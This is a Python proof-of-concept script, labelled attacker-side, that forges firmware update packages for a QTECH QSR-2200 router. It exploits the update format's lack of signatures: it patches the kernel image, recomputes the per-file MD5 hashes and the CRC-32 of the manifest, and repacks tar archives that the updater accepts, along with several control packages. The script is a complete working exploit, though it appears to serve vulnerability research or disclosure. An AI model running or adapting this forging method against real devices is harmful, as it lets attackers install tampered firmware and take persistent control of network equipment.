#!/usr/bin/env python3
"""Attacker-side PoC for QTECH QSR-2200-10TBX-AC 1.2.2 (B14-23): forge accepted firmware packages.

The vendor package (.bin) is a tar with Image / dtb / bootloader / METAINFO / OPTMETA.
METAINFO = [u32 BE json length][JSON][u32 BE CRC-32(JSON)]; the JSON lists one *MD5* per file.
There is no signature anywhere, so anyone who edits a payload only has to recompute the MD5s
(and the keyless CRC-32 over the JSON) to obtain a package the updater accepts.

usage: python3 -I make_forged_image.py <vendor_payload_dir> <out_dir>

Output (in <out_dir>):
  evil_ok.bin          modified kernel Image (banner rebranded) + restamped METAINFO, OPTMETA "9.9.9"
  evil_stale.bin       same modified Image but the ORIGINAL METAINFO  (negative control: must be rejected)
  evil_noboot.bin      like evil_ok.bin but without the bootloader member and its manifest entry
  ctl_vendor_repacked.bin  vendor members in a new tar (control, expected to be accepted)
  ctl_stale_dtb.bin    one-byte dtb change, vendor METAINFO kept (control, expected to be rejected)
  forge_report.txt     hashes   (ctl_vendor_original.bin = the vendor .bin itself, copied by the caller)
"""
import gzip
import hashlib
import io
import json
import struct
import sys
import tarfile
import zlib
from pathlib import Path

MARK_OLD = b"jenkins@agent-bsr"          # builder identity inside the kernel banner
MARK_NEW = b"attacker@lab.arpa"          # same length (17 bytes) -> in-place patch
POC_VERSION = "9.9.9"
POC_NAME = "poc_B14-23_9.9.9.bin"


def md5(b):
    return hashlib.md5(b).hexdigest()


def parse_meta(raw):
    n = struct.unpack('>I', raw[:4])[0]
    body = raw[4:4 + n]
    crc = struct.unpack('>I', raw[4 + n:8 + n])[0]
    assert len(raw) == 8 + n and crc == (zlib.crc32(body) & 0xffffffff), 'unexpected METAINFO framing'
    return json.loads(body.decode())


def build_meta(meta):
    body = json.dumps(meta, indent=2).encode() + b'\n'
    return struct.pack('>I', len(body)) + body + struct.pack('>I', zlib.crc32(body) & 0xffffffff)


def rebrand_kernel(image):
    """Unwrap the vendor zimg container, patch the banner, gzip again, rebuild the container."""
    start, size = struct.unpack_from('<II', image, 8)
    assert image[4:8] == b'zimg'
    kernel = zlib.decompress(image[start:start + size], 31)
    hits = kernel.count(MARK_OLD)
    assert hits >= 1, 'builder string not found in kernel'
    kernel = kernel.replace(MARK_OLD, MARK_NEW)
    packed = gzip.compress(kernel, compresslevel=9, mtime=0)
    out = bytearray(image[:start]) + packed
    struct.pack_into('<I', out, 12, len(packed))
    out = bytes(out)
    assert zlib.decompress(out[start:start + len(packed)], 31) == kernel
    return out, hits, kernel


def make_tar(members):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode='w', format=tarfile.PAX_FORMAT) as tf:
        for name, data, mode in members:
            ti = tarfile.TarInfo(name)
            ti.size = len(data)
            ti.mode = mode
            ti.mtime = 1796798072
            ti.uname = ti.gname = 'attacker'
            tf.addfile(ti, io.BytesIO(data))
    return buf.getvalue()


def main():
    payload = Path(sys.argv[1])
    out = Path(sys.argv[2])
    out.mkdir(parents=True, exist_ok=True)
    report = []

    def say(*a):
        line = ' '.join(str(x) for x in a)
        print(line)
        report.append(line)

    vendor = {n: (payload / n).read_bytes() for n in ('Image', 'dtb', 'bootloader', 'METAINFO', 'OPTMETA')}
    meta = parse_meta(vendor['METAINFO'])
    say('vendor METAINFO', json.dumps(meta))
    say('vendor md5  Image=%s dtb=%s bootloader=%s' % (
        md5(vendor['Image']), md5(vendor['dtb']), md5(vendor['bootloader'])))
    say('vendor OPTMETA', vendor['OPTMETA'].decode().strip().replace('\n', ' '))

    image, hits, _ = rebrand_kernel(vendor['Image'])
    say('patched kernel banner builder string %r -> %r (%d occurrence(s)); Image re-gzipped' % (
        MARK_OLD.decode(), MARK_NEW.decode(), hits))
    say('forged md5  Image=%s (differs from vendor: %s)' % (md5(image), md5(image) != md5(vendor['Image'])))

    def stamped(entries):
        m = {'model': meta['model'], 'files': entries}
        return build_meta(m)

    e = {x['type']: x for x in meta['files']}
    opt = json.dumps({'image_name': POC_NAME, 'version': POC_VERSION}, indent=2).encode() + b'\n'

    # 1) fully consistent forgery
    ok_meta = stamped([{'type': 'dtb', 'hash': md5(vendor['dtb'])},
                       {'type': 'image', 'hash': md5(image)},
                       {'type': 'bootloader', 'hash': md5(vendor['bootloader'])}])
    ok = make_tar([('./Image', image, 0o644), ('./METAINFO', ok_meta, 0o644), ('./OPTMETA', opt, 0o644),
                   ('./bootloader', vendor['bootloader'], 0o644), ('./dtb', vendor['dtb'], 0o755)])
    (out / 'evil_ok.bin').write_bytes(ok)
    say('evil_ok.bin      size=%d md5=%s  METAINFO(crc32-restamped)=%s' % (
        len(ok), md5(ok), json.dumps(parse_meta(ok_meta))))

    # 2) negative control: modified Image, but the vendor manifest still names the vendor MD5
    stale = make_tar([('./Image', image, 0o644), ('./METAINFO', vendor['METAINFO'], 0o644),
                      ('./OPTMETA', opt, 0o644), ('./bootloader', vendor['bootloader'], 0o644),
                      ('./dtb', vendor['dtb'], 0o755)])
    (out / 'evil_stale.bin').write_bytes(stale)
    say('evil_stale.bin   size=%d md5=%s  (vendor METAINFO kept -> MD5 mismatch expected)' % (len(stale), md5(stale)))

    # 3) forgery without the bootloader member (manifest entries are attacker-controlled too)
    nb_meta = stamped([{'type': 'dtb', 'hash': md5(vendor['dtb'])}, {'type': 'image', 'hash': md5(image)}])
    nb = make_tar([('./Image', image, 0o644), ('./METAINFO', nb_meta, 0o644), ('./OPTMETA', opt, 0o644),
                   ('./dtb', vendor['dtb'], 0o755)])
    (out / 'evil_noboot.bin').write_bytes(nb)
    say('evil_noboot.bin  size=%d md5=%s  (no ./bootloader, %d manifest entries)' % (len(nb), md5(nb), 2))

    # controls (expected results in the vendor fs.checkBinary): accepted / rejected
    vendor_members = [('./Image', vendor['Image'], 0o644), ('./METAINFO', vendor['METAINFO'], 0o644),
                      ('./OPTMETA', vendor['OPTMETA'], 0o644), ('./bootloader', vendor['bootloader'], 0o644),
                      ('./dtb', vendor['dtb'], 0o755)]
    rep = make_tar(vendor_members)
    (out / 'ctl_vendor_repacked.bin').write_bytes(rep)
    say('ctl_vendor_repacked.bin  size=%d md5=%s  (vendor members in a new tar: control, expected <nil>)'
        % (len(rep), md5(rep)))
    i = vendor['dtb'].find(b'qtech,qsr2200')
    assert i > 0
    dtb = vendor['dtb'][:i] + b'poc' + vendor['dtb'][i + 3:]
    stale_dtb = make_tar(vendor_members[:-1] + [('./dtb', dtb, 0o755)])
    (out / 'ctl_stale_dtb.bin').write_bytes(stale_dtb)
    say('ctl_stale_dtb.bin  size=%d md5=%s  (dtb model string qtech,qsr2200 -> poc, vendor METAINFO kept: '
        'control, expected "dtb corrupted")' % (len(stale_dtb), md5(stale_dtb)))
    say('ctl_vendor_original.bin: copy of the vendor .bin (zip member) unchanged: control, expected <nil>')

    (out / 'forge_report.txt').write_text('\n'.join(report) + '\n')


if __name__ == '__main__':
    main()
